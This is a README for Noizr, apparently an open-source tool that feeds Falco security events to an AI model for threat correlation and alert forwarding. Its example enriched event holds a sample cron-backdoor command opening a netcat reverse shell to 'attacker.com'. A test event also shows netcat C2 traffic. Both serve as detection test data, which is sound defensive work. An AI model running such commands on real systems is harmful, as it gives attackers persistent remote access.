# Noizr - Universal SOC AI Plugin

Noizr is a modular, scalable system for processing security events from Falco and other security tools. It uses AI to analyze and correlate events, identifying real threats and providing detailed summaries and recommendations.

## Architecture Overview

Noizr uses a microservices architecture with three main components that work together to process security events:

```
┌────────────────┐     ┌─────────────┐     ┌────────────────┐     ┌───────────────┐
│                │     │             │     │                │     │               │
│  Security      │────▶│   Event     │────▶│  Redis Stream  │────▶│     Event     │
│  Tools (Falco) │     │  Receiver   │     │  (Raw Events)  │     │   Processor   │
│                │     │             │     │                │     │   (AI-based)  │
└────────────────┘     └─────────────┘     └────────────────┘     └───────┬───────┘
                                                                          │
                                                                          │ Enriched
                                                                          │ Events
                                                                          ▼
                       ┌────────────────┐     ┌────────────────┐     ┌───────────────┐
                       │                │     │                │     │  Redis List   │
                       │    External    │◀────│     Event      │◀────│  (Processed   │
                       │    Systems     │     │   Forwarder    │     │    Events)    │
                       │                │     │                │     │               │
                       └────────────────┘     └────────────────┘     └───────────────┘
```

### Data Flow

1. Security tools (e.g., Falco) send events to the Event Receiver via webhooks
2. Raw events are stored in Redis Streams for efficient time-series processing
3. The Event Processor periodically analyzes recent events using AI to:
   - Correlate related events
   - Determine if events represent a real threat
   - Generate a detailed summary and recommendation
4. High-confidence threats are stored as enriched events in a Redis list (`noizr:enriched_events`)
5. The Alert Forwarder consumes events from the Redis list and forwards them to external systems (e.g., SIEMs, alerting platforms)

## Docker Images

Noizr provides separate Docker images for each component, following microservices best practices:

- **`ghcr.io/noizr/noizr-receiver`** - Event Receiver service
- **`ghcr.io/noizr/noizr-processor`** - AI Event Processor service  
- **`ghcr.io/noizr/noizr-forwarder`** - Alert Forwarder service

Each image contains only the necessary binary and runtime dependencies, providing:
- Smaller attack surface
- Faster deployments
- Independent scaling
- Better resource utilization

## Components

### Event Receiver

The Event Receiver provides a webhook API for receiving security events from various sources.

- HTTP service that listens on a configurable port
- Currently supports Falco events at `/api/events/falco`
- Validates and standardizes incoming events
- Stores events in Redis Streams for processing
- Includes health check endpoint at `/health`

Example Falco event JSON structure:
```json
{
  "output": "Suspicious process spawned in container (user=root command=sh container=webapp)",
  "priority": "Warning",
  "rule": "Launch Privileged Shell",
  "source": "container",
  "time": "2023-11-10T14:53:12.345Z",
  "output_fields": {
    "user.name": "root",
    "proc.cmdline": "sh -c echo 'hello'",
    "container.id": "61616161",
    "container.name": "webapp"
  }
}
```

### Redis Event Store

Redis Streams are used as the central event store, providing:

- Time-ordered event storage
- Efficient retrieval of events within a time window
- Persistence for events that are waiting or in progress

Key Redis structures used:
- `noizr:events:raw` - Stream of raw security events that are not handled yet
- `noizr:enriched_events` - List of enriched events waiting for the forwarder. Without a forwarder it keeps the newest 1000
- `noizr:enriched_events:forwarding` - Enriched events being delivered

### Event Processor

The AI-powered Event Processor analyzes security events to identify threats:

- Groups events by workload and analyzes a group once it has been idle for 60 seconds, has collected for 5 minutes, or holds 100 events
- Uses OpenAI's GPT models to analyze events (extensible to other AI providers)
- Drops events the AI judges benign, and threats below `min_confidence_score`
- Keeps events in Redis until they are handled, so an OpenAI outage or a restart delays alerts but does not lose them
- Passes on events the AI cannot analyze with a confidence of 0 and a severity taken from the Falco priority
- Runs as a single instance, because events are correlated in memory
- Enriches events with summaries, severity ratings, and remediation recommendations

The AI analysis uses a specialized prompt that instructs the model to:
1. Analyze security events for patterns indicating real threats
2. Determine a severity level (Low, Medium, High, Critical)
3. Provide a concise summary of the threat
4. Recommend mitigation actions
5. Assign a confidence score to the analysis

Example of an enriched event:
```json
{
  "id": "b78a4d2e1c06f952",
  "originalEvents": [
    {
      "output": "Suspicious process spawned in container (user=root command=sh container=webapp)",
      "priority": "Warning",
      "rule": "Launch Privileged Shell",
      "source": "container",
      "time": "2023-11-10T14:53:12.345Z",
      "output_fields": {
        "user.name": "root",
        "proc.cmdline": "sh -c echo 'hello'",
        "container.id": "61616161",
        "container.name": "webapp"
      }
    },
    {
      "output": "File created below /etc by untrusted program (user=root command=sh file=/etc/cron.d/backdoor)",
      "priority": "Critical",
      "rule": "File Created Below /etc",
      "source": "container",
      "time": "2023-11-10T14:53:14.456Z",
      "output_fields": {
        "user.name": "root",
        "proc.cmdline": "sh -c echo '* * * * * root /bin/nc -e /bin/bash attacker.com 4444' > /etc/cron.d/backdoor",
        "container.id": "61616161",
        "container.name": "webapp",
        "fd.name": "/etc/cron.d/backdoor"
      }
    }
  ],
  "summary": "Possible container compromise and persistence mechanism via cron job backdoor",
  "severity": "Critical",
  "recommendation": "Immediately isolate the container, investigate the source of the compromise, verify image integrity, and review container privileges",
  "createdAt": "2023-11-10T14:54:00.123Z",
  "confidenceScore": 0.95
}
```

### Alert Forwarder

The Alert Forwarder delivers processed alerts to external systems:

- Takes enriched events from the Redis list
- Forwards enriched events to a configurable webhook endpoint
- Provides authentication via bearer tokens
- Retries with exponential backoff, then puts the event back in the queue. A webhook may receive the same event twice, so use its `id` to spot repeats
- Can be disabled if not needed

## Setup and Deployment

### Prerequisites

- Kubernetes cluster
- Helm 3+
- Docker (for building and local development)
- OpenAI API key (or other AI provider credentials)
- Redis (standalone or cluster)

### Detailed Installation with Helm

1. Clone the repository:
   ```bash
   git clone https://github.com/your-org/noizr.git
   cd noizr
   ```

2. Create a values file with your configuration:
   ```bash
   cat > values-custom.yaml << EOF
   config:
     openai:
       api_key: "your-openai-api-key"  # or existingSecret: a secret with the key "api-key"
       model: "gpt-6-luna"

   processor:
     correlationTimeframeMinutes: 5
     minConfidenceScore: 0.7
     idleProcessingThresholdSeconds: 60

   forwarder:
     enabled: true
     url: "https://your-webhook-endpoint.com"
     authToken: "your-webhook-auth-token"
     retryCount: 3

   receiver:
     replicaCount: 2
     service:
       type: ClusterIP  # Change to LoadBalancer if needed for external access
   
   redis:
     enabled: true  # Set to false if using an external Redis instance
     auth:
       password: "your-secure-redis-password"  # Leave empty for auto-generated
     master:
       persistence:
         size: 8Gi
   EOF
   ```

3. Install with Helm:
   ```bash
   helm dependency update ./deployments/helm
   helm install noizr ./deployments/helm -f values-custom.yaml
   ```

4. Verify the installation:
   ```bash
   kubectl get pods -l app=noizr-receiver
   kubectl get pods -l app=noizr-processor
   kubectl get pods -l app=noizr-forwarder
   ```

5. Access the receiver service:
   ```bash
   # If using ClusterIP
   kubectl port-forward svc/noizr-receiver 8080:8080

   # If using LoadBalancer
   export SERVICE_IP=$(kubectl get svc noizr-receiver -o jsonpath='{.status.loadBalancer.ingress[0].ip}')
   echo "Service available at: http://$SERVICE_IP:8080"
   ```

### Using External Redis

If you're using an existing Redis instance:

1. Update your values file:
   ```yaml
   redis:
     enabled: false  # Disable built-in Redis
   
   config:
     redis:
       address: "your-redis-host:6379"
       password: "your-redis-password"
       db: 0
   ```

2. Ensure your Redis instance is configured with:
   - Persistence enabled (AOF or RDB)
   - Enough memory for your expected event volume
   - Network access from your Kubernetes cluster

### Docker Build and Push

There is one image per component, selected with `--target`:

```bash
for c in receiver processor forwarder; do
  docker build -f deployments/docker/Dockerfile --target $c -t your-registry.com/your-org/noizr-$c:dev .
  docker push your-registry.com/your-org/noizr-$c:dev
done

# Update Helm values to use your images
cat > values-image.yaml << EOF
receiver:
  image:
    repository: your-registry.com/your-org/noizr-receiver
    tag: dev

processor:
  image:
    repository: your-registry.com/your-org/noizr-processor
    tag: dev

forwarder:
  image:
    repository: your-registry.com/your-org/noizr-forwarder
    tag: dev
EOF

# Apply the updated image values
helm upgrade noizr ./deployments/helm -f values-custom.yaml -f values-image.yaml
```

## Configuration

Noizr is configured via a YAML configuration file and environment variables, with the following key options:

### Server Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `server.port` | HTTP server port | 8080 |

### Redis Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `redis.address` | Redis server address | "localhost:6379" |
| `redis.password` | Redis password | "" |
| `redis.db` | Redis database index | 0 |

### OpenAI Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `openai.api_key` | OpenAI API key | "" |
| `openai.base_url` | Address of an OpenAI-compatible server | *OpenAI* |
| `openai.model` | Model to use | "gpt-6-luna" |
| `openai.reasoning_effort` | Reasoning effort. Leave empty for models without reasoning | "low" for the default model |
| `openai.temperature` | Model temperature (randomness), used when `reasoning_effort` is empty or "none" | 0.1 |
| `openai.max_tokens` | Maximum tokens in one response, including reasoning | 4096 |
| `openai.timeout` | Time limit for one request | "60s" |
| `openai.system_prompt` | Custom system prompt | *Built-in default* |

### Forwarder Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `forwarder.enabled` | Enable the forwarder | false |
| `forwarder.url` | Webhook URL | "https://example.com/webhook" |
| `forwarder.auth_token` | Authentication token | "" |
| `forwarder.retry_count` | Number of retries | 3 |

### Processor Settings

| Parameter | Description | Default |
|-----------|-------------|---------|
| `processor_settings.correlation_timeframe_minutes` | Event correlation window | 5 |
| `processor_settings.min_confidence_score` | Minimum confidence threshold | 0.7 |
| `processor_settings.idle_processing_threshold_seconds` | Flush batch if no events arrive for this many seconds | 60 |

## Development

### Project Structure

```
/
├── cmd/
│   ├── receiver/       # Webhook receiver service
│   ├── processor/      # AI processor service
│   ├── forwarder/      # Alert forwarder service
├── pkg/
│   ├── models/         # Shared data models
│   ├── store/          # Store implementation (Redis)
│   ├── ai/             # AI client implementations
│   ├── config/         # Configuration
│   ├── logger/         # Logging utilities
├── deployments/
│   ├── helm/           # Helm charts
│   ├── docker/         # Dockerfiles
├── README.md
└── go.mod
```

### Local Development

For local development:

1. Start Redis locally:
   ```bash
   docker run -d -p 6379:6379 --name noizr-redis redis:alpine
   ```

2. Create a local config file:
   ```bash
   cat > config.yaml << EOF
   server:
     port: 8080
   redis:
     address: "localhost:6379"
     password: ""
     db: 0
   openai:
     api_key: "your-openai-api-key"
     model: "gpt-6-luna"
   processor_settings:
     correlation_timeframe_minutes: 5
     min_confidence_score: 0.7
     idle_processing_threshold_seconds: 60
   forwarder:
     enabled: false
   EOF
   ```

3. Run the services (each in a separate terminal):
   ```bash
   # Run the receiver
   go run ./cmd/receiver --config config.yaml --log-level debug
   
   # Run the processor
   go run ./cmd/processor --port 8081 --config config.yaml --log-level debug
   
   # Run the forwarder if needed
   go run ./cmd/forwarder --port 8082 --config config.yaml --log-level debug
   ```

### Testing

Run the tests with:

```bash
go test ./...

# Run with coverage
go test -cover ./...

# Generate coverage report
go test -coverprofile=coverage.out ./...
go tool cover -html=coverage.out
```

## Example: Sending and Testing Events

### Sending a Falco Event

To test the system, you can send a sample Falco event:

```bash
curl -X POST http://localhost:8080/api/events/falco \
  -H "Content-Type: application/json" \
  -d '{
    "output": "Suspicious outbound connection to C2 server (user=root command=nc ip=203.0.113.100)",
    "priority": "Critical",
    "rule": "Outbound Connection to C2 Server",
    "source": "syscall",
    "output_fields": {
      "user.name": "root",
      "proc.cmdline": "nc 203.0.113.100 4444",
      "fd.sip": "10.0.0.2",
      "fd.dip": "203.0.113.100",
      "fd.dport": 4444
    }
  }'
```

### Testing the Full Pipeline

To test the entire pipeline, including the AI processing and forwarding:

1. Set up a test webhook receiver (e.g., using Webhook.site or RequestBin)
2. Configure the forwarder to send to your test endpoint:
   ```yaml
   forwarder:
     enabled: true
     url: "https://webhook.site/your-unique-id"
     auth_token: ""
   ```
3. Send several related security events
4. Check the processor logs to see the AI analysis
5. Verify the enriched event is received at your test webhook endpoint

## Monitoring and Operations

### Prometheus Metrics

Every component serves Prometheus metrics on `/metrics` and its health on `/health`. With the Prometheus Operator, set `monitoring.enabled` to create a PodMonitor. The metrics include:

- Event processing rates and latencies
- AI analysis times
- Error counts
- Queue sizes
- AI tokens used

### Logging

Noizr uses structured JSON logging with configurable levels:
- `debug` - Detailed debugging information
- `info` - General operational information
- `warn` - Warning conditions
- `error` - Error conditions

Logs can be collected using standard Kubernetes logging tools like Fluentd, Logstash, or the ELK stack.

### Resource Requirements

Recommended resource allocations:

| Component | CPU | Memory |
|-----------|-----|--------|
| Receiver | 0.5-1 cores | 512MB-1GB |
| Processor | 1-2 cores | 1-2GB |
| Forwarder | 0.5 cores | 512MB |
| Redis | 1-2 cores | 2-4GB |

For high-volume environments, scale the receiver horizontally and increase Redis resources.

### Backup and Recovery

To back up the system:
1. Set up Redis persistence (AOF and RDB)
2. Regularly back up Redis data
3. Store configuration securely

To restore:
1. Deploy Noizr components
2. Restore Redis data
3. Apply saved configuration

## Troubleshooting

### Common Issues

#### Event Receiver Issues

**Problem**: Events are not being received
- Verify network connectivity to the receiver
- Check for HTTP status codes in the logs
- Ensure the receiver service is running (`kubectl get pods`)

**Problem**: Events are received but not stored
- Check Redis connectivity in receiver logs
- Verify Redis authentication settings

#### Processor Issues

**Problem**: Events are not being processed
- Check if the processor is running (`kubectl get pods`)
- Look for errors in the processor logs
- Verify OpenAI API key is valid
- Check if the correlation timeframe is too short

**Problem**: AI analysis is too slow
- Lower `openai.reasoning_effort`, or use a faster model

#### Forwarder Issues

**Problem**: Processed events are not being forwarded
- Verify the forwarder is enabled in the configuration
- Check the target webhook URL is accessible
- Look for retry errors in the forwarder logs

### Debugging

You can check the Redis store directly to debug issues:

```bash
# Get a shell in the Redis pod
kubectl exec -it noizr-redis-master-0 -- redis-cli

# List raw events in the stream
XRANGE noizr:events:raw - +   # only events that are not handled yet

# Check enriched events waiting for the forwarder
LRANGE noizr:enriched_events 0 -1
```

## Extending Noizr

### Adding New Event Sources

To add support for new event sources:

1. Create a new endpoint in the Event Receiver `cmd/receiver/main.go`:
   ```go
   router.HandleFunc("/api/events/new-source", func(w http.ResponseWriter, r *http.Request) {
       var event models.NewSourceEvent
       
       decoder := json.NewDecoder(r.Body)
       if err := decoder.Decode(&event); err != nil {
           // Handle error
       }
       
       // Process and store the event
   }).Methods("POST")
   ```

2. Define appropriate data models in `pkg/models/event.go`:
   ```go
   // NewSourceEvent represents events from the new source
   type NewSourceEvent struct {
       // Define fields
   }
   ```

3. Add parsing logic for the new event format

### Implementing Additional AI Providers

To add support for alternative AI providers:

1. Create a new package in `pkg/ai/` (e.g., `pkg/ai/azureopenai/`)
2. Implement the `ai.Provider` interface:
   ```go
   package azureopenai

   // Implementation of the Provider interface
   type Provider struct {
       // Provider-specific fields
   }
   
   func New(config ...) ai.Provider {
       // Initialize provider
   }
   
   // Implement required interface methods
   func (p *Provider) AnalyzeEvents(ctx context.Context, events []models.FalcoEvent) (*models.EnrichedEvent, error) {
       // Provider-specific implementation
   }
   
   func (p *Provider) Close() error {
       // Cleanup logic
   }
   ```

3. Add configuration options in `pkg/config/config.go`
4. Update the processor to use the new provider

## Performance Optimization

### Handling High Event Volumes

For high-volume environments:

1. Scale the receiver horizontally:
   ```bash
   kubectl scale deployment noizr-receiver --replicas=5
   ```

2. Optimize Redis:
   - Use Redis Cluster for horizontal scaling
   - Configure appropriate maxmemory settings
   - Set up proper eviction policies

3. Process events in batches:
   - Raise `processor_settings.idle_processing_threshold_seconds` to group more events per request
   - Implement batch processing to reduce API calls

### Reducing AI Costs

To optimize AI usage and costs:

1. Use pre-filtering to reduce events sent to AI
2. Implement caching for similar event patterns
3. Consider using less expensive models for initial screening
4. Use token optimization techniques in your prompts

## Future Roadmap

Planned enhancements for Noizr:

1. **Additional Event Sources**
   - Support for CloudTrail logs
   - Support for Wazuh events
   - Generic webhook adapter for custom sources

2. **Enhanced AI Capabilities**
   - Local model support (e.g., llama.cpp)
   - Hybrid approach using rules + AI
   - Fine-tuning for specific security domains

3. **Visualization and UI**
   - Web dashboard for event monitoring
   - Threat visualization and timeline
   - Interactive remediation recommendations

4. **Advanced Correlation**
   - Cross-source event correlation
   - Persistent threat tracking
   - Attack chain reconstruction

## License

This project is licensed under the Apache License, Version 2.0 - see the LICENSE file for details.

## Contributing

Contributions are welcome! Please feel free to submit a Pull Request.

## Support

For support, please open an issue on the GitHub repository or contact the maintainers.

## Testing with Simulated Attacks

Noizr includes a test script that simulates a complete attack sequence to demonstrate the system's correlation and analysis capabilities.

### Using the Attack Simulation Script

The `test-attack-sequence.sh` script sends a sequence of six Falco events that represent different stages of a container escape and data exfiltration attack:

1. **Initial Access**: Shell spawned in a container
2. **Reconnaissance**: Sensitive file access
3. **Privilege Escalation**: Adding CAP_SYS_ADMIN capability
4. **Container Escape**: Mount operation from inside container
5. **Data Exfiltration**: Outbound connection to C2 server
6. **Persistence**: Cron job creation

#### Prerequisites

Before running the test script, ensure:

1. Redis is running:
   ```bash
   make dev-env
   ```

2. The receiver component is running:
   ```bash
   ./bin/receiver --config ./my-config.yaml --log-level debug
   ```

3. The processor component is running:
   ```bash
   ./bin/processor --port 8081 --config ./my-config.yaml --log-level debug
   ```

#### Running the Test

Execute the script:

```bash
./test-attack-sequence.sh
```

The script will send each event with a 7-second delay between them, showing the progress and status of each request.

#### Expected Results

Watch the processor's output to see:

1. Each event being processed individually
2. Events being correlated as part of the same attack sequence
3. AI analysis detecting the attack pattern
4. A comprehensive security event with:
   - Detailed attack summary
   - Severity assessment
   - Recommended actions
   - Confidence score

#### Customizing the Test

You can modify the script to adjust:

- The delay between events (DELAY_BETWEEN_EVENTS variable)
- The API endpoint (API_ENDPOINT variable)
- The details of individual events to test different scenarios

This test script is valuable for demonstrating Noizr's capabilities, testing your configuration, and understanding how the system processes attack sequences.

## Quick-start

```bash
# compile all three binaries
make build

# start the receiver & processor (debug for extra logs)
./bin/receiver  --config my-config.yaml --log-level debug &
./bin/processor --port 8081 --config my-config.yaml --log-level debug &

# start the forwarder **only if `forwarder.enabled: true`**
./bin/forwarder --port 8082 --config my-config.yaml --log-level info &
```

## Runtime architecture

```
Falco → receiver  (stores raw events in Redis stream)
             ↓
        processor (correlates, calls OpenAI, writes enriched events to
                   Redis list `noizr:enriched_events`)
             ↓
         forwarder (takes events from the list, HTTP-POSTs to your webhook)
```

The processor will flush a workload batch when:

* the correlation-window (`correlation_timeframe_minutes`) is reached **or**
* no new events for `idle_processing_threshold_seconds`.

Idle checks run every second and include both "idle time" and "total time"
in the debug log line:  
`IDLE CHECK: Workload … idle for 45s (threshold: 60s) | total 2m15s | events: 12`

## Kubernetes Deployment

### Install Noizr

```bash
# Install Noizr with custom values
helm dependency update ./deployments/helm 
helm upgrade --install noizr -n noizr --create-namespace ./deployments/helm -f values-custom.yaml
```

### Install Falco with Noizr Integration

Install Falco in the same namespace, configured to send events to the Noizr receiver:

```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update

helm upgrade --install falco falcosecurity/falco \
  --namespace noizr --create-namespace \
  --set falco.http_output.enabled=true \
  --set falco.http_output.url="http://noizr-receiver.noizr.svc.cluster.local:8080/api/events/falco" \
  --set falco.json_output=true \
  --set json_include_output_property=true
```

This one-liner installs Falco with:
- JSON-formatted output
- HTTP output enabled and pointing to the Noizr receiver service
- 5-second timeout for HTTP requests

### Deploy Falco Event Generator

To test the system with realistic security events, deploy the Falco event generator:

```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update

# wait for the noizr deployment to be ready
kubectl wait --for=condition=ready pod -l app.kubernetes.io/instance=noizr -n noizr

helm upgrade --install eg falcosecurity/event-generator \
  --namespace noizr --create-namespace \
  --set config.command=run \
  --set config.loop=false \
  --set-string config.sleep="0s" \
  --set-string config.actions='syscall.(RunShellUntrusted|ChangeThreadNamespace|ReadSensitiveFileUntrusted|WriteBelowBinaryDir|NetcatRemoteCodeExecutionInContainer|InterpretedProcsOutboundNetworkActivity|SetSetuidOrSetgidBit|ScheduleCronJobs|RemoveBulkDataFromDisk|ModifyShellConfigurationFile)$'
```

This command deploys the event generator to:
- Generate a variety of security events that will trigger Falco rules
- Run each action once (non-looping)
- Execute actions without delay between them
- Focus on common attack patterns like untrusted shells, namespace changes, sensitive file access, and more

You should see events flowing from Falco to Noizr within seconds of deployment.

## Configuration reference (`my-config.yaml`)

```yaml
server:
  port: 8080

redis:
  address: "localhost:6379"
  password: ""
  db: 0

openai:
  api_key: "<your-key>"
  model: "gpt-6-luna"
  reasoning_effort: "low"
  max_tokens: 4096
  # system_prompt: "optional custom prompt"

# Forward every enriched event as JSON to an external HTTP endpoint.
# The forwarder binary must be running and `enabled` set to true.
forwarder:
  enabled: true
  url: "https://webhook.site/<id>"
  auth_token: ""           # optional Bearer token
  retry_count: 3           # exponential back-off retries on failure

processor_settings:
  correlation_timeframe_minutes: 5   # batch window
  min_confidence_score: 0.7
  idle_processing_threshold_seconds: 60  # flush early if idle
```

## New / renamed keys

| Key | Default | Description |
|-----|---------|-------------|
| `forwarder.enabled` | `false` | Start the forwarder and send webhook requests |
| `forwarder.auth_token` | `""` | Added *Authorization: Bearer* header |
| `forwarder.retry_count` | `3` | Times a failed POST is retried with back-off |
| `processor_settings.idle_processing_threshold_seconds` | `60` | Flush batch if no events arrive for this many seconds |

## Logging

Use `--log-level debug` to enable verbose, pretty-printed JSON output of each
incoming Falco event. Helper functions `logger.IsDebug()/IsInfo()` replace
direct checks on *logrus* levels, avoiding extra imports.

## Testing

The repo ships with `test-attack-sequence.sh` which replays a sample Falco
JSON stream. Launch all three services (receiver, processor, forwarder) then
run:

```bash
./test-attack-sequence.sh
```

You should see:
* Receiver logs each Falco event.
* Processor logs `Stored processed event …` followed by `Processed workload …`.
* Forwarder logs `forwarded event … (severity …)` and the webhook receives the JSON.

## Development

### Local Development Environment

```bash
# Start Redis in Docker
make dev-env

# Run components in development mode
make run-receiver
make run-processor
make run-forwarder

# Stop development environment
make dev-env-stop
```

### Building Docker Images

```bash
# Build the images for this machine
make docker-build

# Build for linux/amd64 and linux/arm64, and push
make docker-push
```

## Troubleshooting

### Common Issues

1. **Redis Connection Errors**: Ensure Redis is running and accessible. Check the Redis password if authentication is enabled.

2. **OpenAI API Errors**: Verify your API key is valid and has sufficient quota.

3. **Forwarder Not Sending Events**: Check that `forwarder.enabled` is set to `true` in your config file.

4. **Falco Not Sending Events**: Verify the Falco HTTP output is correctly configured to point to your Noizr receiver endpoint.

### Viewing Logs

```bash
# View logs for each component
kubectl logs -l app=noizr-receiver
kubectl logs -l app=noizr-processor
kubectl logs -l app=noizr-forwarder
kubectl logs -l app=falco
```
